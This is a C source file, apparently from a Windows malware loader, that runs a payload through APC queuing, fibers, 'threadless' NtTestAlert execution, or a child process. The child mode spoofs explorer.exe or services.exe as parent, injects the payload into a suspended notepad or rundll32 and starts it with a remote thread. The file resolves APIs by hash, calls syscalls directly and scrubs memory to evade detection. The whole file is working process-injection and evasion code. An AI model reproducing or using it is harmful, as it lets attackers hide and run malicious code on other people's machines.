
#include "launch.h"
#include <winternl.h>

#ifndef NT_SUCCESS
#define NT_SUCCESS(s) (((LONG)(s)) >= 0)
#endif

#ifdef dbg_on
#define dbg(m) ss_dbg(m)
#else
#define dbg(m) ((void)0)
#endif

#ifdef launch

#ifndef launch_mode
#define launch_mode 0
#endif

extern const unsigned int g_h_convertthreadtofiberex;
extern const unsigned int g_h_createfiberex;
extern const unsigned int g_h_switchtofiber;

typedef void* (WINAPI* lc_convertfiber_t)(void*, unsigned long);
typedef void* (WINAPI* lc_createfiber_t)(size_t, size_t, unsigned long,
                                          void (*)(void*), void*);
typedef void (WINAPI* lc_switchfiber_t)(void*);

static lc_convertfiber_t g_lc_convert;
static lc_createfiber_t g_lc_create;
static lc_switchfiber_t g_lc_switch;
static void* g_lc_main_fiber;

static void (*g_lc_exec)(void*);
static volatile int g_lc_ran;

static void ss_launch_entry(void* arg) {
    g_lc_ran = 1;
    if (g_lc_exec)
        g_lc_exec(arg);
}

static unsigned long ss_thread_sink(unsigned long long param) {
    (void)param;
    return 0;
}

static int lc_fiber_fns(ctx_t* ctx) {
    PVOID base;
    if (g_lc_convert && g_lc_create && g_lc_switch)
        return 1;
    base = ctx->kernelbase ? ctx->kernelbase : ctx->kernel32;
    if (!base)
        return 0;
    if (!g_lc_convert)
        g_lc_convert = (lc_convertfiber_t)ss_export_by_hash(ctx, base, g_h_convertthreadtofiberex);
    if (!g_lc_create)
        g_lc_create = (lc_createfiber_t)ss_export_by_hash(ctx, base, g_h_createfiberex);
    if (!g_lc_switch)
        g_lc_switch = (lc_switchfiber_t)ss_export_by_hash(ctx, base, g_h_switchtofiber);
    return (g_lc_convert && g_lc_create && g_lc_switch) ? 1 : 0;
}

static int lc_apc(ctx_t* ctx, void* arg) {
    HANDLE h = 0;
    long st;
    (void)ctx;
    if (!ssn_NtQueueApcThread) {
        dbg("launch_fallback:ssnq");
        return 1;
    }
    if (!ssn_NtResumeThread) {
        dbg("launch_fallback:ssnr");
        return 1;
    }
    if (!ssn_NtCreateThreadEx) {
        dbg("launch_fallback:ssnc");
        return 1;
    }
    st = sl_NtCreateThreadEx(&h, 0x1FFFFF , 0,
                             (HANDLE)-1 ,
                             (void*)ss_thread_sink, arg,
                             0x1u  | 0x4u ,
                             0ULL, 0ULL, 0ULL, 0);
    if (!NT_SUCCESS(st) || !h) {
        dbg("launch_fallback:cte");
        return 1;
    }
    st = sl_NtQueueApcThread(h, (void*)ss_launch_entry, arg, 0, 0);
    if (!NT_SUCCESS(st)) {

        sl_NtResumeThread(h, 0);
        dbg("launch_fallback:apc");
        return 1;
    }
    st = sl_NtResumeThread(h, 0);
    if (!NT_SUCCESS(st)) {

        dbg("launch_fallback:rsm");
        return 1;
    }
    dbg("launch_apc");

    return 0;
}

static int lc_fiber(ctx_t* ctx, void* arg) {
    void* fiber;
    if (!lc_fiber_fns(ctx)) {
        dbg("launch_fallback:fib");
        return 1;
    }
    g_lc_main_fiber = g_lc_convert(0, 0);
    if (!g_lc_main_fiber) {
        dbg("launch_fallback:ctf");
        return 1;
    }
    fiber = g_lc_create(0x10000 , 0x200000 , 0,
                        (void (*)(void*))ss_launch_entry, arg);
    if (!fiber) {

        dbg("launch_fallback:cfb");
        return 1;
    }
    dbg("launch_fiber");
    g_lc_switch(fiber);

    return 0;
}

static int lc_threadless(ctx_t* ctx, void* arg) {
    long st;
    (void)ctx;
    if (!ssn_NtQueueApcThread) {
        dbg("launch_fallback:ssnq");
        return 1;
    }
    if (!ssn_NtTestAlert) {
        dbg("launch_fallback:ssnt");
        return 1;
    }
    st = sl_NtQueueApcThread((HANDLE)(ULONG_PTR)-2 ,
                             (void*)ss_launch_entry, arg, 0, 0);
    if (!NT_SUCCESS(st)) {
        dbg("launch_fallback:apc");
        return 1;
    }
    dbg("launch_threadless");

    st = sl_NtTestAlert();
    (void)st;
    if (g_lc_ran)
        return 0;
    dbg("launch_fallback:alert");
    return 1;
}

typedef struct {
    ctx_t* ctx;
    unsigned char* region;
    size_t len;
} LC_EXEC_ARG;

#ifndef child_image_dos
#ifdef child_image_rundll
#define child_image_dos L"C:/Windows/System32/rundll32.exe"
#else
#define child_image_dos L"C:\\Windows\\System32\\notepad.exe"
#endif
#endif

#ifndef PROC_THREAD_ATTRIBUTE_PARENT_PROCESS
#define PROC_THREAD_ATTRIBUTE_PARENT_PROCESS 0x00020000
#endif
#ifndef EXTENDED_STARTUPINFO_PRESENT
#define EXTENDED_STARTUPINFO_PRESENT 0x00080000
#endif
#ifndef PROCESS_CREATE_PROCESS
#define PROCESS_CREATE_PROCESS 0x0080
#endif
#ifndef PROCESS_QUERY_LIMITED_INFORMATION
#define PROCESS_QUERY_LIMITED_INFORMATION 0x1000
#endif
#ifndef STATUS_INFO_LENGTH_MISMATCH
#define STATUS_INFO_LENGTH_MISMATCH ((long)0xC0000004L)
#endif
#define sysinfo_class_processes 5

extern const unsigned int g_h_initializeprocthreadattributelist;
extern const unsigned int g_h_updateprocthreadattribute;
extern const unsigned int g_h_createprocessw;
extern const unsigned int g_h_getlasterror;
extern const unsigned int g_h_terminateprocess;

typedef int(WINAPI* LC_INITATTR)(void*, unsigned long, unsigned long, size_t*);
typedef int(WINAPI* LC_UPDATTR)(void*, unsigned long, unsigned long long,
                                void*, size_t, void*, size_t*);
typedef int(WINAPI* LC_CREATEPROCW)(const wchar_t*, wchar_t*, void*, void*,
                                    int, unsigned long, void*, const wchar_t*,
                                    void*, void*);
typedef int(WINAPI* LC_TERMPROC)(void*, unsigned int);
typedef unsigned int(WINAPI* LC_LASTERR)(void);

static void* lc_w32(ctx_t* ctx, unsigned int hash) {
    PVOID base = ctx->kernelbase ? ctx->kernelbase : ctx->kernel32;
    if (!base)
        base = ctx->kernel32;
    if (!base)
        return 0;
    return ss_export_by_hash(ctx, base, hash);
}

static void* lc_alloc(size_t size) {
    void* base = 0;
    unsigned long long sz = (unsigned long long)size;
    if (!ssn_NtAllocateVirtualMemory)
        return 0;
    if (!NT_SUCCESS(sl_NtAllocateVirtualMemory((HANDLE)-1, &base, 0, &sz,
                                               MEM_RESERVE | MEM_COMMIT,
                                               PAGE_READWRITE)))
        return 0;
    return base;
}

static void lc_free(void* base) {
    unsigned long long sz = 0;
    if (ssn_NtFreeVirtualMemory)
        sl_NtFreeVirtualMemory((HANDLE)-1, &base, &sz, 0x8000 );
}

static void lc_dbg_val(const char* tag, unsigned int v) {
#ifdef dbg_on
    static const char hx[] = "0123456789abcdef";
    char buf[64];
    int i = 0, j;
    while (*tag && i < 40)
        buf[i++] = *tag++;
    buf[i++] = ':';
    for (j = 28; j >= 0; j -= 4)
        buf[i++] = hx[(v >> j) & 0xF];
    buf[i] = 0;
    dbg(buf);
#else
    (void)tag; (void)v;
#endif
}

static void lc_zero(void* p, size_t n) {
    unsigned char* b = (unsigned char*)p;
    while (n--)
        *b++ = 0;
}

static size_t lc_slen(const char* s) {
    size_t n = 0;
    while (s[n])
        n++;
    return n;
}

static int lc_wci_eq(const WCHAR* s, unsigned int bytes, const char* asc) {
    unsigned int n = bytes / 2, k;
    if (n != (unsigned int)lc_slen(asc))
        return 0;
    for (k = 0; k < n; k++) {
        char c = (char)s[k];
        if (c >= 'a' && c <= 'z') c = (char)(c - 32);
        {
            char e = asc[k];
            if (e >= 'a' && e <= 'z') e = (char)(e - 32);
            if (c != e)
                return 0;
        }
    }
    return 1;
}

static unsigned int lc_child_parent(ctx_t* ctx) {
    unsigned char* buf = 0;
    unsigned long long sz = 1u << 21;
    unsigned long ret = 0;
    long st;
    int tries;
    (void)ctx;
    for (tries = 0; tries < 3; tries++) {
        buf = (unsigned char*)lc_alloc((size_t)sz);
        if (!buf)
            return 0;
        st = sl_NtQuerySystemInformation(sysinfo_class_processes, buf,
                                         (unsigned long)sz, &ret);
        if (NT_SUCCESS(st))
            break;
        lc_free(buf);
        buf = 0;
        if (st == STATUS_INFO_LENGTH_MISMATCH && ret >= 0x10000 &&
            (unsigned long long)ret + 0x10000 > sz)
            sz = (unsigned long long)ret + 0x10000;
        else
            return 0;
    }
    if (!buf)
        return 0;
    {
        unsigned int found = 0;
        int pass;
        for (pass = 0; pass < 2 && !found; pass++) {
            SYSTEM_PROCESS_INFORMATION* spi = (SYSTEM_PROCESS_INFORMATION*)buf;
            for (;;) {
                unsigned int pid = (unsigned int)(ULONG_PTR)spi->UniqueProcessId;
                if (pid > 8 &&
                    lc_wci_eq(spi->ImageName.Buffer, spi->ImageName.Length,
                              pass == 0 ? "explorer.exe" : "services.exe")) {
                    found = pid;
                    break;
                }
                if (!spi->NextEntryOffset)
                    break;
                spi = (SYSTEM_PROCESS_INFORMATION*)((unsigned char*)spi +
                                                    spi->NextEntryOffset);
            }
        }
        lc_free(buf);
        return found;
    }
}

static int lc_child(ctx_t* ctx, void* arg) {
    LC_EXEC_ARG* a = (LC_EXEC_ARG*)arg;
    HANDLE hParent = 0, hProc = 0, hThr = 0, hThr2 = 0;
    unsigned int ppid, cpid = 0;
    void* list = 0;
    int spoofed = 0;
    long st;

    if (!ssn_NtQuerySystemInformation || !ssn_NtOpenProcess ||
        !ssn_NtWriteVirtualMemory || !ssn_NtCreateThreadEx ||
        !ssn_NtAllocateVirtualMemory || !ssn_NtProtectVirtualMemory ||
        !ssn_NtFreeVirtualMemory) {
        dbg("launch_child_fssn");
        return 1;
    }
    ppid = lc_child_parent(ctx);
    if (!ppid) {
        dbg("launch_child_nopp");
        return 1;
    }
    lc_dbg_val("launch_child_pp", ppid);
    {
        OBJECT_ATTRIBUTES oa;
        CLIENT_ID cid;
        lc_zero(&oa, sizeof(oa));
        oa.Length = (ULONG)sizeof(oa);
        cid.UniqueProcess = (HANDLE)(ULONG_PTR)ppid;
        cid.UniqueThread = 0;
        st = sl_NtOpenProcess((void**)&hParent,
                              PROCESS_CREATE_PROCESS |
                                  PROCESS_QUERY_LIMITED_INFORMATION,
                              &oa, &cid);
        if (!NT_SUCCESS(st) || !hParent) {
            lc_dbg_val("launch_child_fop", (unsigned int)st);
            return 1;
        }
    }

    {
        LC_INITATTR init = (LC_INITATTR)lc_w32(ctx, g_h_initializeprocthreadattributelist);
        LC_UPDATTR upd = (LC_UPDATTR)lc_w32(ctx, g_h_updateprocthreadattribute);
        if (init && upd) {
            size_t need = 0, need2 = 0;
            init(0, 1, 0, &need);
            if (need && need <= 256) {
                list = lc_alloc(need + 16);
                if (list) {
                    need2 = need;
                    if (!init(list, 1, 0, &need2) ||
                        !upd(list, 0, PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
                             &hParent, sizeof(hParent), 0, 0)) {
                        lc_free(list);
                        list = 0;
                    } else
                        spoofed = 1;
                }
            }
        }
    }
    dbg(spoofed ? "launch_child_spoof" : "launch_child_nospoof");
    (void)spoofed;
    {
        STARTUPINFOEXW si;
        PROCESS_INFORMATION pi;
        LC_CREATEPROCW cpw = (LC_CREATEPROCW)lc_w32(ctx, g_h_createprocessw);
        unsigned long flags = 0x4 ;
        if (!cpw) {
            dbg("launch_child_fapi");
            if (list)
                lc_free(list);
            return 1;
        }
        lc_zero(&si, sizeof(si));
        lc_zero(&pi, sizeof(pi));
        si.StartupInfo.cb = (DWORD)(list ? sizeof(si) : sizeof(STARTUPINFOW));
        if (list) {
            si.lpAttributeList = (PVOID)list;
            flags |= EXTENDED_STARTUPINFO_PRESENT;
        }
        if (!cpw(child_image_dos, 0, 0, 0, 0, flags, 0, 0,
                 &si.StartupInfo, &pi)) {
            LC_LASTERR le = (LC_LASTERR)lc_w32(ctx, g_h_getlasterror);
            lc_dbg_val("launch_child_fspawn", le ? le() : 0);
            if (list)
                lc_free(list);
            return 1;
        }
        if (list)
            lc_free(list);
        hProc = pi.hProcess;
        hThr = pi.hThread;
        cpid = pi.dwProcessId;
    }
    lc_dbg_val("launch_child_ok", cpid);

    {
        void* base = 0;
        unsigned long long sz = (unsigned long long)a->len;
        unsigned long long wr = 0;
        unsigned long old = 0;
        int inj = 0;
        st = sl_NtAllocateVirtualMemory(hProc, &base, 0, &sz,
                                        MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
        if (NT_SUCCESS(st) && base) {
            st = sl_NtWriteVirtualMemory(hProc, base, a->region,
                                         (unsigned long long)a->len, &wr);
            if (NT_SUCCESS(st) && wr == (unsigned long long)a->len) {
                st = sl_NtProtectVirtualMemory(hProc, &base, &sz,
                                               PAGE_EXECUTE_READ, &old);
                if (NT_SUCCESS(st))
                    st = sl_NtCreateThreadEx((void**)&hThr2,
                                             0x1FFFFF ,
                                             0, hProc, base, 0,
                                             0 , 0ULL, 0ULL, 0ULL, 0);
            }
        }
        if (NT_SUCCESS(st))
            inj = 1;
        if (!inj) {
            LC_TERMPROC tp = (LC_TERMPROC)lc_w32(ctx, g_h_terminateprocess);
            lc_dbg_val("launch_child_finj", (unsigned int)st);
            if (tp)
                tp(hProc, 0);
            if (ctx->NtClose) {
                ctx->NtClose(hThr);
                ctx->NtClose(hProc);
            }
            if (hThr2 && ctx->NtClose)
                ctx->NtClose(hThr2);
            return 1;
        }
    }
    if (ctx->NtClose) {
        ctx->NtClose(hParent);
        ctx->NtClose(hThr);
        ctx->NtClose(hThr2);
        ctx->NtClose(hProc);
    }

    ss_scrub_free(ctx, a->region, a->len);
    return 0;
}

static int lc_mode_is(const char* a, const char* b) {
    while (*a && *b) {
        char ca = *a, cb = *b;
        if (ca >= 'a' && ca <= 'z') ca = (char)(ca - 32);
        if (cb >= 'a' && cb <= 'z') cb = (char)(cb - 32);
        if (ca != cb)
            return 0;
        a++;
        b++;
    }
    return *a == *b;
}

static int lc_select(const char* mode) {
    if (!mode)
        return launch_mode;
    if (lc_mode_is(mode, "thread"))
        return 0;
    if (lc_mode_is(mode, "apc"))
        return 1;
    if (lc_mode_is(mode, "fiber"))
        return 2;
    if (lc_mode_is(mode, "threadless"))
        return 3;
    if (lc_mode_is(mode, "child"))
        return 4;
    return -1;
}

#endif

int ss_launch(ctx_t* ctx, void* entry, void* arg, const char* mode) {
    (void)ctx; (void)entry; (void)arg; (void)mode;
#ifdef launch
    int sel;
    if (!entry) {
        dbg("launch_fallback:nentry");
        return 1;
    }
    g_lc_exec = (void (*)(void*))entry;
    g_lc_ran = 0;
    sel = lc_select(mode);
    switch (sel) {
    case 1:
        return lc_apc(ctx, arg);
    case 2:
        return lc_fiber(ctx, arg);
    case 3:
        return lc_threadless(ctx, arg);
    case 4:
        return lc_child(ctx, arg);
    case 0:
        return 1;
    default:
        dbg("launch_fallback:mode");
        return 1;
    }
#else
    return 1;
#endif
}
